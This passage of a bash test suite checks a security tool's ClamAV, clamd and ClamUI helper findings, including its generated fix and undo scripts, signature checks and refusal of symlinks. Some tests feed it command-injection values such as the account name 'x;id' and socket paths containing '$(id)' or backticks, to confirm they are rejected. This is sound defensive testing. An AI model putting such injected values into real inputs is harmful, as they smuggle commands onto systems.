    [[ "${F_FIX[0]:-}" == "fix_clamav_install clamd" && "${F_SEV[0]}" == info && "${F_TITLE[0]}" == *"clamd is not installed" \
       && "${F_MANUAL[0]}" == *"it offers to start clamd for ClamUI." ]] && echo "clamui-offers-clamd"
    # No ClamAV at all: the packages first, then the helper (it needs only ClamUI), both before one restart.
    HAVE=""; case_
    i=$(fi_ "ClamUI's helper for changing ClamAV settings is not installed")
    [[ "${F_FIX[0]:-}" == "fix_clamav_install clamav clamav-freshclam clamd" && $i -eq 1 && "${F_FIX[i]}" == "fix_clamui_helper 0.6.2 x86_64" \
       && "${F_WARN[0]}" == *"needs a reboot|"* && "${F_WARN[i]}" == *"needs a reboot|"* && "${CHECK_SKIPPED[check_deep_malware]:-}" == "ClamAV is not installed" ]] && echo "helper-offered-without-clamav"
    HAVE="clamscan freshclam"
    # Without rpm-ostree (dnf): clamd alone needs no "freshclam" step.
    IS_OSTREE=0; case_
    [[ "${F_MANUAL[0]:-}" == "sudo dnf install clamd"$'\n'"# Then run the check again: it offers to start clamd for ClamUI." && -z "${F_FIX[0]}" ]] && echo "dnf-clamd-alone-manual"
    IS_OSTREE=1; case_
    i=$(fi_ "ClamUI's helper for changing ClamAV settings is not installed")
    [[ $i -ne 99 && "${F_FIX[i]}" == "fix_clamui_helper 0.6.2 x86_64" && "${F_SEV[i]}" == info && "${F_WARN[i]}" == *"needs a reboot|"* \
       && "${F_MANUAL[i]}" == *"VALIDSIG"* && -z "$(bash -n <<< "${F_MANUAL[i]}" 2>&1)" ]] && echo "missing-helper-is-offered"
    # The manual steps check the key itself (its fingerprint, and no other
    # key) before the signature, and stop otherwise.
    [[ "${F_MANUAL[i]}" == *"gpg --batch --homedir gnupg --with-colons --fingerprint"*"= '${_CLAMUI_KEY_FPR} ' ] || stop"*"--verify"* ]] && echo "helper-manual-checks-the-key"
    # A key that cannot check the helper: the finding stays, without a fix.
    kf=$(declare -f _clamui_key_problem); _clamui_key_problem() { echo "ClamUI's signing key that comes with Security Check (X) has expired"; }; case_
    i=$(fi_ "ClamUI's helper for changing ClamAV settings is not installed")
    [[ $i -ne 99 && -z "${F_FIX[i]}" && "${F_DETAIL[i]}" == *"has expired, so the helper's signature cannot be"* ]] && echo "helper-not-offered-with-a-bad-key"
    eval "$kf"
    # ... not while it waits for the restart, and not without ClamUI's version.
    RPMOSTREE_JSON='{"deployments":[{"staged":true,"requested-local-packages":["clamui-privileged-helper-0.6.2-1.x86_64"]},{"booted":true}]}'; case_
    [[ "$(fi_ "ClamUI's helper")" -eq 99 && "${CHECK_NOTE[check_deep_malware]:-}" == *"waiting for the restart: clamui-privileged-helper-0.6.2-1.x86_64"* ]] && echo "pending-helper-not-offered"
    RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]}]}'; CV=""; case_
    [[ "$(fi_ "ClamUI's helper")" -eq 99 && "${CHECK_NOTE[check_deep_malware]:-}" == *"ClamUI's version could not be read"* ]] && echo "helper-needs-clamui-version"
    CV=0.6.2
    # An older helper layered from a file: a note, and an update in its place.
    mkdir -p "$CR/usr/bin"; : > "$CR/usr/bin/clamui-apply-preferences"; HV=0.6.1
    RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[],"requested-local-packages":["clamui-privileged-helper-0.6.1-1.x86_64"]}]}'; case_
    i=$(fi_ "ClamUI's helper (0.6.1)")
    [[ $i -ne 99 && "${F_FIX[i]}" == "fix_clamui_helper 0.6.2 x86_64 clamui-privileged-helper-0.6.1-1.x86_64" \
       && "${CHECK_NOTE[check_deep_malware]:-}" == *"ClamUI's helper is version 0.6.1, ClamUI 0.6.2"* ]] && echo "helper-mismatch-offers-update"
    HV=0.6.2; case_
    [[ "$(fi_ "ClamUI's helper")" -eq 99 ]] && echo "matching-helper-is-fine"
    # A helper newer than ClamUI is never replaced by an older one.
    HV=0.7.0; RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[],"requested-local-packages":["clamui-privileged-helper-0.7.0-1.x86_64"]}]}'; case_
    [[ "$(fi_ "ClamUI's helper")" -eq 99 && "${CHECK_NOTE[check_deep_malware]:-}" == *"helper is version 0.7.0, ClamUI 0.6.2"* ]] && echo "helper-never-goes-backwards"
    HV=0.6.2
    RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]}]}'

    # clamd installed: Fedora's scan.conf has the LocalSocket line twice, both off.
    HAVE="clamscan freshclam clamd"; mkdir -p "$CR/etc/clamd.d" "$CR/run/clamd.scan"
    printf '##\n#Example\n# Path to a local socket file the daemon will listen on.\n#LocalSocket /run/clamd.scan/clamd.sock\n#LocalSocket /run/clamd.scan/clamd.sock\nUser clamscan\n' > "$CR/etc/clamd.d/scan.conf"
    case_
    i=$(fi_ "ClamUI cannot use clamd")
    [[ $i -ne 99 && "${F_FIX[i]}" == "fix_clamd_setup 1 1 1 disabled 0 /var/lib/clamav /run/clamd.scan/clamd.sock" && "${F_SEV[i]}" == info \
       && "${F_AFTER[i]}" == "LocalSocket /run/clamd.scan/clamd.sock; clamd@scan.service on and running; freshclam tells clamd about new definitions" \
       && "${F_WARN[i]}" == "uses memory|"* && -z "$(bash -n <<< "${F_MANUAL[i]}" 2>&1)" && "$(scans)" -eq 1 ]] && echo "clamd-not-set-up-found"
    # ... while the definitions are missing: the finding, with manual steps only (no fix that would fail).
    defs; case_
    i=$(fi_ "ClamUI cannot use clamd")
    [[ "$(fi_ "ClamAV has no virus definitions")" -lt "$i" && $i -ne 99 && -z "${F_FIX[i]}" && "${F_DETAIL[i]}" == *"once they are"*"downloaded"* \
       && -z "$(bash -n <<< "${F_MANUAL[i]}" 2>&1)" ]] && echo "clamd-no-fix-without-definitions"
    defs 0
    # Running, its socket there, reachable: notes only; no NotifyClamd yet: a finding that only adds it.
    printf '#LocalSocket /run/clamd.scan/clamd.sock\nLocalSocket /run/clamd.scan/clamd.sock\n' > "$CR/etc/clamd.d/scan.conf"
    rm -f "$CR/run/clamd.scan/clamd.sock"; python3 -c 'import socket, sys; socket.socket(socket.AF_UNIX).bind(sys.argv[1])' "$CR/run/clamd.scan/clamd.sock"
    CLAMD_SVC=enabled; CLAMD_ACTIVE=1; case_
    i=$(fi_ "freshclam does not tell clamd")
    [[ "$(fi_ "ClamUI cannot")" -eq 99 && $i -ne 99 && "${F_FIX[i]}" == "fix_clamd_setup 0 1 0 enabled 1 /var/lib/clamav" \
       && "${CHECK_NOTE[check_deep_malware]:-}" == *"clamd runs (clamd@scan.service, socket /run/clamd.scan/clamd.sock)"* \
       && "${CHECK_NOTE[check_deep_malware]:-}" == *"On-access scanning (clamav-clamonacc.service) is off"* ]] && echo "clamd-running-notify-offered"
    printf 'NotifyClamd /etc/clamd.d/scan.conf\n' >> "$CR/etc/freshclam.conf"; case_
    [[ "$(fi_ "freshclam does not tell clamd")" -eq 99 && "$(fi_ "ClamUI cannot")" -eq 99 && "$(fi_ "SELinux")" -eq 99 ]] && echo "clamd-all-set"
    # Running, but not turned on (is-enabled): offered the fix that turns it on; scan.conf untouched.
    CLAMD_SVC=disabled; case_
    i=$(fi_ "clamd runs for ClamUI, but does not start with the system")
    [[ $i -ne 99 && "${F_FIX[i]}" == "fix_clamd_setup 0 0 1 disabled 1 /var/lib/clamav" && "$(fi_ "ClamUI cannot use clamd")" -eq 99 \
       && "${F_MANUAL[i]}" == *"sudo systemctl enable clamd@scan.service"* && -z "$(bash -n <<< "${F_MANUAL[i]}" 2>&1)" ]] && echo "clamd-running-not-enabled-offered"
    # ... also when it is on only until the restart.
    CLAMD_SVC=enabled-runtime; case_
    [[ "${F_FIX[$(fi_ "clamd runs for ClamUI, but does not start")]:-}" == "fix_clamd_setup 0 0 1 enabled-runtime 1 /var/lib/clamav" ]] && echo "clamd-runtime-only-not-set-up"
    CLAMD_SVC=enabled
    [[ "${CHECK_NOTE[check_deep_malware]:-}" == *"antivirus_can_scan_system can stay off"* ]] && echo "antivirus-boolean-only-a-note"
    # The desktop user cannot open the socket: its folder belongs to clamd's group.
    # (The folder's group is given by a stub: no group is created on the test machine.)
    FAKEGRP=virusgroup; REACH=""; case_
    i=$(fi_ "ClamUI cannot reach clamd")
    [[ $i -ne 99 && "${F_FIX[i]}" == "fix_clamd_group ${U} virusgroup 0" && "${F_WARN[i]}" == "log in again|"* && -z "$(bash -n <<< "${F_MANUAL[i]}" 2>&1)" ]] && echo "clamd-group-offered"
    FAKEGRP=root; case_
    [[ "$(fi_ "ClamUI cannot reach clamd")" -eq 99 && "${CHECK_NOTE[check_deep_malware]:-}" == *"${U} cannot open clamd's socket"* ]] && echo "clamd-other-group-only-a-note"
    REACH=1; FAKEGRP=""
    # Taking the account out of the group again: only when it is in it, and never a failed undo.
    fix_clamd_group "$U" virusgroup 0
    mkdir -p "$W/grp-bin"
    printf '#!/bin/bash\necho "$IDG"\n' > "$W/grp-bin/id"; printf '#!/bin/bash\necho "gpasswd $*" >> "%s"; exit 3\n' "$W/grp.log" > "$W/grp-bin/gpasswd"; chmod 755 "$W/grp-bin/id" "$W/grp-bin/gpasswd"
    : > "$W/grp.log"; IDG="$U wheel" PATH="$W/grp-bin:$PATH" bash "$W/clam-fix.undo"; r1=$?; l1=$(cat "$W/grp.log")
    IDG="$U wheel virusgroup" PATH="$W/grp-bin:$PATH" bash "$W/clam-fix.undo"; r2=$?
    [[ $r1 -eq 0 && -z "$l1" && $r2 -eq 0 && "$(cat "$W/grp.log")" == "gpasswd -d $U virusgroup" ]] && echo "group-undo-only-when-a-member"
    # In the group already, but the socket still cannot be opened: another cause, reported without a usermod.
    ig=$(declare -f _in_group); _in_group() { [[ "$2" == virusgroup ]]; }
    FAKEGRP=virusgroup; REACH=""; case_
    i=$(fi_ "ClamUI cannot reach clamd, although $U is in the group virusgroup")
    [[ $i -ne 99 && -z "${F_FIX[i]}" && "${F_MANUAL[i]}" != *usermod* && "${F_DETAIL[i]}" == *"the group is not what"* \
       && "${F_MANUAL[i]}" == *"ls -ld '/run/clamd.scan' '/run/clamd.scan/clamd.sock'"* \
       && "$(fi_ "ClamUI cannot reach clamd: ")" -eq 99 && -z "$(bash -n <<< "${F_MANUAL[i]}" 2>&1)" ]] && echo "clamd-group-member-other-cause"
    # The fix, run for an account that is in the group already: no usermod, and no undo that would take it out.
    fix_clamd_group "$U" virusgroup 0
    [[ "$(cat "$W/clam-fix.sh")" != *usermod* && -z "$(tr -d '\n' < "$W/clam-fix.undo")" ]] && echo "group-undo-never-removes-a-membership-it-did-not-add"
    # Only a ClamAV group and a plain account name: anything else builds no
    # script at all.
    rm -f "$W/clam-fix.sh"
    ! fix_clamd_group "$U" wheel 0 && ! fix_clamd_group 'x;id' virusgroup 0 && ! fix_clamd_group 'Bad User' clamav 0 \
        && ! fix_clamd_group "$U" virusgroup 'x' && [[ ! -e "$W/clam-fix.sh" ]] && echo "clamd-group-args-checked"
    eval "$ig"; REACH=1; FAKEGRP=""
    # An account name useradd makes with a dot (jane.doe) or capitals is
    # passed to usermod; a name the fix does not pass gets the manual steps
    # only, no fix.
    ( _in_group() { return 1; }; rm -f "$W/clam-fix.sh"
      fix_clamd_group jane.doe clamav 0 && grep -qx 'usermod -aG clamav jane.doe' "$W/clam-fix.sh" \
          && _clamd_user_ok Jane.Doe && _clamd_user_ok 'jdoe$' && ! _clamd_user_ok .jane && ! _clamd_user_ok "$(printf 'a%.0s' {1..33})" \
          && DESKTOP_USER='Jane Doe' FAKEGRP=virusgroup REACH="" case_ && i=$(fi_ "ClamUI cannot reach clamd: Jane Doe is not in the group virusgroup") \
          && [[ $i -ne 99 && -z "${F_FIX[i]}" && "${F_MANUAL[i]}" == *"usermod -aG"* ]] ) && echo "clamd-group-dotted-name-and-odd-name-manual"
    # The group's line is copied to /etc/group as other root files are
    # written: never through a link or in a folder others can change, a
    # copy beside it put in its place; a group in /etc/group already needs
    # no copy.
    ( _in_group() { return 1; }; rm -f "$W/clam-fix.sh"
      fix_clamd_group jane.doe clamav 0 \
          && grep -qx '_root_file_ok /etc/group || exit 1' "$W/clam-fix.sh" \
          && grep -qx 'tmp=$(mktemp /etc/group.XXXXXX) || exit 1' "$W/clam-fix.sh" \
          && grep -qx '_root_replace "$tmp" /etc/group || exit 1' "$W/clam-fix.sh" \
          && grep -qx '_root_file_ok() {' "$W/clam-fix.sh" \
          && ! grep -qF '>> /etc/group' "$W/clam-fix.sh" && [[ -z "$(bash -n "$W/clam-fix.sh" 2>&1)" ]] \
          && fix_clamd_group jane.doe clamav 1 && ! grep -qF '/etc/group' "$W/clam-fix.sh" \
          && grep -qx 'usermod -aG clamav jane.doe' "$W/clam-fix.sh" ) && echo "clamd-group-etc-group-written-safely"
    # The copy itself, run against a group file in the root-only test
    # folder (getent and usermod stubbed): the line is added, the file
    # keeps its mode, and a link in its place is refused, untouched.
    ( _in_group() { return 1; }; rm -f "$W/clam-fix.sh"
      GB="$W/grp-bin"; GF="$RW/group"; mkdir -p "$GB"
      printf '#!/bin/bash\n[[ "$*" == "group clamav" ]] && echo "clamav:x:983:"\n' > "$GB/getent"
      printf '#!/bin/bash\necho "usermod $*" >> "%s"\n' "$W/grp-usermod.log" > "$GB/usermod"
      chmod 755 "$GB/getent" "$GB/usermod"; : > "$W/grp-usermod.log"
      printf 'root:x:0:\nwheel:x:10:bdatest\n' > "$GF"; chmod 640 "$GF"
      fix_clamd_group jane.doe clamav 0 && sed "s#/etc/group#${GF}#g" "$W/clam-fix.sh" > "$W/grp-fix.sh" \
          && ! grep -qF '/etc/group' "$W/grp-fix.sh" \
          && PATH="$GB:$PATH" bash "$W/grp-fix.sh" > "$W/grp-fix.out" 2>&1 \
          && [[ "$(cat "$GF")" == $'root:x:0:\nwheel:x:10:bdatest\nclamav:x:983:' && "$(stat -c %a "$GF")" == 640 && ! -L "$GF" ]] \
          && grep -qx 'usermod -aG clamav jane.doe' "$W/grp-usermod.log" && ok1=1
      # Run again: the group is there now, so nothing is copied twice.
      PATH="$GB:$PATH" bash "$W/grp-fix.sh" > "$W/grp-fix.out" 2>&1 && [[ "$(grep -c '^clamav:' "$GF")" == 1 ]] && ok2=1
      printf 'root:x:0:\n' > "$W/grp.target"; rm -f "$GF"; ln -s "$W/grp.target" "$GF"
      rc=1
      if ! PATH="$GB:$PATH" bash "$W/grp-fix.sh" > "$W/grp-fix.out" 2>&1 \
          && [[ -L "$GF" && "$(cat "$W/grp.target")" == root:x:0: ]] && grep -q 'it is a link' "$W/grp-fix.out" \
          && ! compgen -G "$RW/group.??????" > /dev/null && [[ "${ok1:-}${ok2:-}" == 11 ]]; then rc=0; fi
      rm -f "$GF" "$W/grp.target"; exit "$rc" ) && echo "clamd-group-etc-group-copy-run"
    # Only an absolute socket path of plain characters is taken from scan.conf (it goes into pasted commands).
    cp "$CR/etc/clamd.d/scan.conf" "$W/scan.keep"
    printf 'LocalSocket /run/x$(id)\n' > "$CR/etc/clamd.d/scan.conf"; s1=$(_clamd_socket)
    printf '#LocalSocket /run/a`b`\n' > "$CR/etc/clamd.d/scan.conf"; s2=$(_clamd_socket)
    printf 'LocalSocket /run/clamd.scan/clamd@1.sock\n' > "$CR/etc/clamd.d/scan.conf"; s3=$(_clamd_socket)
    printf 'LocalSocket /run/clamd.scan/../x.sock\n' > "$CR/etc/clamd.d/scan.conf"; s4=$(_clamd_socket)
    printf '#LocalSocket /run/./clamd.sock\n' > "$CR/etc/clamd.d/scan.conf"; s5=$(_clamd_socket)
    printf 'LocalSocket /run//clamd.sock\n' > "$CR/etc/clamd.d/scan.conf"; s6=$(_clamd_socket)
    printf 'LocalSocket /run/clamd.scan/..\n' > "$CR/etc/clamd.d/scan.conf"; s7=$(_clamd_socket)
    cp "$W/scan.keep" "$CR/etc/clamd.d/scan.conf"
    [[ -z "$s1" && -z "$s2" && "$s3" == "live /run/clamd.scan/clamd@1.sock" && -z "$s4$s5$s6$s7" ]] \
        && _clamd_sock_ok /run/clamd.scan/.clamd..sock && ! fix_clamd_setup 1 0 0 enabled 0 /var/lib/clamav /run/../clamd.sock \
        && echo "clamd-socket-plain-paths-only"
    # Stopped with its socket on: offered again, without touching scan.conf.
    CLAMD_ACTIVE=0; case_
    [[ "${F_FIX[$(fi_ "ClamUI cannot use clamd")]:-}" == "fix_clamd_setup 0 0 1 enabled 0 /var/lib/clamav /run/clamd.scan/clamd.sock" ]] && echo "clamd-stopped-only-started"
    CLAMD_ACTIVE=1; rm -f "$CR/run/clamd.scan/clamd.sock"

    # The clamd fix, run on copies: only the first "#LocalSocket" line is turned on, NotifyClamd is added once, undo puts all back.
    apply_change() { printf '%s\n' "$1" > "$W/clam-fix.sh"; printf '%s\n' "$2" > "$W/clam-fix.undo"; return 0; }
    printf '#!/bin/bash\necho "systemctl $*" >> "%s"\n' "$W/clam-fix.log" > "$W/clam-bin/systemctl"
    STATE_DIR="$W/clam-state"; RUN_ID=t5c; CURRENT_FINDING=0
    SC="$RW/clamd-scan.conf"; FC2="$RW/clamd-fc.conf"; DB2="$W/clamd-db"; mkdir -p "$DB2"; rm -f "${DB2:?}"/*
    printf '#Example\n# Path to a local socket file\n#LocalSocket /run/clamd.scan/clamd.sock\n#LocalSocket /run/clamd.scan/clamd.sock\nUser clamscan\n' > "$SC"
    printf 'DatabaseMirror database.clamav.net\n#NotifyClamd /path/to/clamd.conf\n' > "$FC2"
    cp "$SC" "$SC.orig"; cp "$FC2" "$FC2.orig"
    mkdir -p "$STATE_DIR/backups/$RUN_ID/f0$(dirname "$SC")"
    cfix() { : > "$W/clam-fix.log"; PATH="$W/clam-bin:$PATH" bash -c 'set -euo pipefail; source "$1"' _ "$1" > "$W/clam-fix.out" 2>&1; }
    fix_clamd_setup 1 1 1 disabled 0 "$DB2" /run/clamd.scan/clamd.sock
    sed -i "s|/etc/freshclam.conf|$FC2|g; s|/etc/clamd.d/scan.conf|$SC|g; s|/etc/clamd.d|$RW|g" "$W/clam-fix.sh" "$W/clam-fix.undo"
    cfix "$W/clam-fix.sh"; rc=$?
    [[ $rc -eq 1 && -z "$(cat "$W/clam-fix.log")" ]] && cmp -s "$SC" "$SC.orig" && cmp -s "$FC2" "$FC2.orig" && grep -q "Nothing was changed" "$W/clam-fix.out" && echo "clamd-fix-waits-for-definitions"
    echo x > "$DB2/main.cvd"; echo x > "$DB2/daily.cld"
    # Only regular files count as definitions, never links to them.
    DB3="$W/clamd-db-links"; rm -rf "$DB3"; mkdir -p "$DB3"; ln -s "$DB2/main.cvd" "$DB3/main.cvd"; ln -s "$DB2/daily.cld" "$DB3/daily.cld"
    ! bash -c "$(_clamd_defs_guard "$DB3")" > /dev/null && bash -c "$(_clamd_defs_guard "$DB2")" && echo "clamd-definitions-links-not-counted"
    cfix "$W/clam-fix.sh"; rc=$?
    [[ $rc -eq 0 && "$(sed -n 3p "$SC")" == "LocalSocket /run/clamd.scan/clamd.sock" && "$(sed -n 4p "$SC")" == "#LocalSocket /run/clamd.scan/clamd.sock" \
       && "$(sed -n 1p "$SC")" == "#Example" && "$(wc -l < "$SC")" -eq 5 \
       && "$(sed -n 2p "$FC2")" == "#NotifyClamd /path/to/clamd.conf" && "$(sed -n 3p "$FC2")" == "# Added by Security Check: tell clamd when new virus definitions arrive" \
       && "$(sed -n 4p "$FC2")" == "NotifyClamd $SC" && "$(wc -l < "$FC2")" -eq 4 \
       && "$(tr '\n' '|' < "$W/clam-fix.log")" == "systemctl enable clamd@scan.service|systemctl restart clamd@scan.service|systemctl try-restart clamav-freshclam.service|" ]] && echo "clamd-fix-one-socket-line-and-notify"
    cfix "$W/clam-fix.undo"
    cmp -s "$SC" "$SC.orig" && cmp -s "$FC2" "$FC2.orig" \
        && [[ "$(tr '\n' '|' < "$W/clam-fix.log")" == "systemctl disable clamd@scan.service|systemctl stop clamd@scan.service|systemctl try-restart clamav-freshclam.service|" ]] && echo "clamd-fix-undo"
    # Undo is line by line: what ClamUI or the user changed after the fix stays.
    cfix "$W/clam-fix.sh"
    printf 'MaxThreads 4\n' >> "$SC"; sed -i 's/^User clamscan$/User clamscan2/' "$SC"; printf 'DatabaseMirror x.example\n' >> "$FC2"
    cfix "$W/clam-fix.undo"
    [[ "$(grep -c '^LocalSocket' "$SC")" -eq 0 && "$(grep -c '^#LocalSocket /run/clamd.scan/clamd.sock$' "$SC")" -eq 2 && "$(tail -n 1 "$SC")" == "MaxThreads 4" \
       && "$(grep -c '^User clamscan2$' "$SC")" -eq 1 && "$(grep -c '^NotifyClamd' "$FC2")" -eq 0 && "$(tail -n 1 "$FC2")" == "DatabaseMirror x.example" ]] && echo "clamd-undo-line-level"
    cp "$SC.orig" "$SC"; cp "$FC2.orig" "$FC2"
    # The undo edits scan.conf when it runs, maybe days later: a link put
    # in its place by then is refused, and nothing is written through it.
    # The fix refuses one too (here freshclam.conf).
    cfix "$W/clam-fix.sh"; mv "$SC" "$SC.real"
    printf 'LocalSocket /run/clamd.scan/clamd.sock\n' > "$W/scan.target"; cp "$W/scan.target" "$W/scan.target.orig"; ln -s "$W/scan.target" "$SC"
    # Run as an undo step is (_UNDO_TRAP): the refused scan.conf fails the
    # step at its end, but NotifyClamd still comes out of freshclam.conf
    # and freshclam is still restarted.
    cundo() { : > "$W/clam-fix.log"; PATH="$W/clam-bin:$PATH" bash -c "${_UNDO_TRAP}"$'\n''source "$1"' _ "$1" > "$W/clam-fix.out" 2>&1; }
    cundo "$W/clam-fix.undo"; rc=$?
    [[ $rc -ne 0 && -L "$SC" ]] && cmp -s "$W/scan.target" "$W/scan.target.orig" && grep -q "it is a link" "$W/clam-fix.out" && oku=1
    [[ $rc -ne 0 && "$(grep -c '^NotifyClamd' "$FC2")" -eq 0 && "$(grep -c '^# Added by Security Check' "$FC2")" -eq 0 ]] \
        && grep -qx 'systemctl try-restart clamav-freshclam.service' "$W/clam-fix.log" && grep -qx 'systemctl disable clamd@scan.service' "$W/clam-fix.log" \
        && echo "clamd-undo-goes-on-after-a-refused-file"
    rm -f "$SC"; mv "$SC.real" "$SC"; cfix "$W/clam-fix.undo"
    cp "$SC.orig" "$SC"; mv "$FC2" "$FC2.real"; cp "$FC2.real" "$W/fc.target"; ln -s "$W/fc.target" "$FC2"
    cfix "$W/clam-fix.sh"; rc=$?
    [[ $rc -ne 0 && -L "$FC2" && "${oku:-}" == 1 ]] && cmp -s "$W/fc.target" "$FC2.real" && grep -q "it is a link" "$W/clam-fix.out" \
        && ! compgen -G "$RW/clamd-fc.conf.??????" > /dev/null && echo "clamd-undo-refuses-a-link"
    rm -f "$FC2"; mv "$FC2.real" "$FC2"; cp "$SC.orig" "$SC"; cp "$FC2.orig" "$FC2"
    # Turning the socket on needs the socket's path (for the undo).
    fix_clamd_setup 1 1 1 disabled 0 "$DB2"; [[ $? -eq 3 ]] && echo "clamd-fix-needs-the-socket"
    fix_clamd_setup 1 1 1 disabled 0 "$DB2" /run/clamd.scan/clamd.sock
    sed -i "s|/etc/freshclam.conf|$FC2|g; s|/etc/clamd.d/scan.conf|$SC|g; s|/etc/clamd.d|$RW|g" "$W/clam-fix.sh" "$W/clam-fix.undo"
    # Run twice: nothing is added the second time.
    cfix "$W/clam-fix.sh"; cp "$SC" "$SC.after"; cp "$FC2" "$FC2.after"; cfix "$W/clam-fix.sh"; rc=$?
    [[ $rc -eq 0 && "$(grep -c '^LocalSocket' "$SC")" -eq 1 && "$(grep -c '^NotifyClamd' "$FC2")" -eq 1 ]] && cmp -s "$SC" "$SC.after" && cmp -s "$FC2" "$FC2.after" && echo "clamd-fix-twice-changes-nothing"
    # A freshclam.conf without a line break at its end gets one before the new lines.
    printf 'DatabaseMirror database.clamav.net' > "$FC2"; cfix "$W/clam-fix.sh"
    [[ "$(sed -n 1p "$FC2")" == "DatabaseMirror database.clamav.net" && "$(sed -n 3p "$FC2")" == "NotifyClamd $SC" ]] && echo "notify-after-a-last-line-without-break"
    # Another socket commented out first stays off: only the line with the socket's path is turned on.
    printf '#LocalSocket /run/other/clamd.sock\n#LocalSocket /run/clamd.scan/clamd.sock\nUser clamscan\n' > "$SC"; cfix "$W/clam-fix.sh"; rc=$?
    [[ $rc -eq 0 && "$(sed -n 1p "$SC")" == "#LocalSocket /run/other/clamd.sock" && "$(sed -n 2p "$SC")" == "LocalSocket /run/clamd.scan/clamd.sock" \
       && "$(grep -c '^LocalSocket' "$SC")" -eq 1 ]] && echo "clamd-fix-turns-on-its-own-socket-line"
    cp "$SC.orig" "$SC"; cp "$FC2.orig" "$FC2"

    # The helper fix, run with the real gpg against a test key; curl, rpm and rpm-ostree are stubs.
    GH="$W/gpg-test"; rm -rf "$GH"; mkdir -m 700 "$GH"; REL="$W/rel"; mkdir -p "$REL" "$W/fixtmp" "$W/helper-bin"
    # (Release 3, not 1: the fix finds the file name in the release's list of files.)
    HR=clamui-privileged-helper-0.6.2-3.x86_64.rpm
    relj() { printf '{"tag_name":"v0.6.2","assets":[%s]}' "$(printf '{"name":"%s"},' "$@" | sed 's/,$//')" > "$REL/v0.6.2"; }
    relj "$HR" "$HR.asc" clamui-privileged-helper-0.6.2-3.aarch64.rpm SHA256SUMS clamui-privileged-helper_0.6.2_amd64.deb
    gpg --batch --homedir "$GH" --pinentry-mode loopback --passphrase '' --quick-gen-key 'Test Signer <t@example.invalid>' ed25519 sign never > /dev/null 2>&1
    TFPR=$(gpg --batch --homedir "$GH" --with-colons --list-keys 2>/dev/null | awk -F: '$1 == "fpr" { print $10; exit }')
    gpg --batch --homedir "$GH" --armor --export "$TFPR" > "$W/test-key.asc" 2>/dev/null
    hsign() { printf 'fake rpm\n' > "$REL/$HR"; rm -f "$REL/$HR.asc"
              gpg --batch --homedir "$GH" --pinentry-mode loopback --passphrase '' --armor --detach-sign -o "$REL/$HR.asc" "$REL/$HR" 2>/dev/null
              (cd "$REL" && sha256sum "$HR" "$HR.asc" > SHA256SUMS); }
    printf '#!/bin/bash\nout=""; u=""\nwhile [ $# -gt 0 ]; do case "$1" in -o) out=$2; shift ;; *) u=$1 ;; esac; shift; done\necho "curl ${u}" >> "%s"\ncp -- "%s/${u##*/}" "$out"\n' "$W/helper.log" "$REL" > "$W/helper-bin/curl"
    printf '#!/bin/bash\nprintf "%%s" "${RPM_SAYS:-clamui-privileged-helper 0.6.2}"\n' > "$W/helper-bin/rpm"
    printf '#!/bin/bash\nif [ "$1" = status ]; then printf "%%s" "${RO_STATUS:-}"; exit 0; fi\necho "rpm-ostree $*" >> "%s"\n' "$W/helper.log" > "$W/helper-bin/rpm-ostree"
    chmod 755 "$W/helper-bin/curl" "$W/helper-bin/rpm" "$W/helper-bin/rpm-ostree"
    hrun() { : > "$W/helper.log"; fix_clamui_helper 0.6.2 x86_64 "${1:-}"
             TMPDIR="$W/fixtmp" PATH="$W/helper-bin:$PATH" bash -c 'set -euo pipefail; umask 022; source "$1"' _ "$W/clam-fix.sh" > "$W/helper.out" 2>&1; }
    _CLAMUI_KEY="$W/test-key.asc"; _CLAMUI_KEY_FPR="$TFPR"; hsign
    hrun; rc=$?
    [[ $rc -eq 0 && -n "$TFPR" && "$(grep -c '^curl https://github.com/linx-systems/clamui/releases/download/v0.6.2/' "$W/helper.log")" -eq 3 \
       && "$(grep -c '^curl https://api.github.com/repos/linx-systems/clamui/releases/tags/v0.6.2$' "$W/helper.log")" -eq 1 \
       && "$(grep '^rpm-ostree' "$W/helper.log")" == "rpm-ostree install $W/fixtmp/"*"/$HR" && -z "$(ls -A "$W/fixtmp")" ]] && echo "helper-good-signature-layered" || cat "$W/helper.out"
    grep -q -- '--apply-live' "$W/clam-fix.sh" || echo "helper-never-applied-live"
    hrun clamui-privileged-helper-0.6.1-1.x86_64
    [[ "$(grep '^rpm-ostree' "$W/helper.log")" == "rpm-ostree install --uninstall=clamui-privileged-helper-0.6.1-1.x86_64 $W/fixtmp/"*"/$HR" ]] && echo "helper-update-replaces-the-old"
    # Undo removes only what this fix layered (a failed fix layered nothing).
    : > "$W/helper.log"; RO_STATUS='{"deployments":[]}' PATH="$W/helper-bin:$PATH" bash "$W/clam-fix.undo"
    r1=$(cat "$W/helper.log")
    RO_STATUS='{"deployments":[{"staged":true,"requested-local-packages":["clamui-privileged-helper-0.6.1-1.x86_64"]},{"booted":true,"requested-local-packages":["clamui-privileged-helper-0.6.2-3.x86_64"]}]}' PATH="$W/helper-bin:$PATH" bash "$W/clam-fix.undo"
    [[ -z "$r1" && "$(cat "$W/helper.log")" == "rpm-ostree uninstall clamui-privileged-helper-0.6.2-3.x86_64" ]] && echo "helper-undo-only-when-layered"
    grep -qF 'rpm-ostree uninstall "$@"' "$W/clam-fix.undo" && ! grep -q 'uninstall \$pk' "$W/clam-fix.undo" && echo "helper-undo-uninstall-quoted"
    # ... and never one only the rollback image still requests (a later update replaced it); nor from a status that is not an object.
    : > "$W/helper.log"
    RO_STATUS='{"deployments":[{"booted":true,"requested-local-packages":["clamui-privileged-helper-0.6.3-1.x86_64"]},{"requested-local-packages":["clamui-privileged-helper-0.6.2-3.x86_64"]}]}' PATH="$W/helper-bin:$PATH" bash "$W/clam-fix.undo"; r2=$?
    RO_STATUS='[{"booted":true,"requested-local-packages":["clamui-privileged-helper-0.6.2-3.x86_64"]}]' PATH="$W/helper-bin:$PATH" bash "$W/clam-fix.undo"; r3=$?
    [[ $r2 -eq 0 && $r3 -eq 0 && -z "$(grep '^rpm-ostree' "$W/helper.log")" ]] && echo "helper-undo-skips-the-rollback-image"
    # The fix keeps a copy of what it layers (root's only); replacing a
    # helper whose copy is kept, the undo puts that one back in the same
    # step, and says so; without the copy it says the old one stays out.
    apply_change() { printf '%s\n' "$1" > "$W/clam-fix.sh"; printf '%s\n' "$2" > "$W/clam-fix.undo"; printf '%s\n' "$3" > "$W/clam-fix.say"; return 0; }
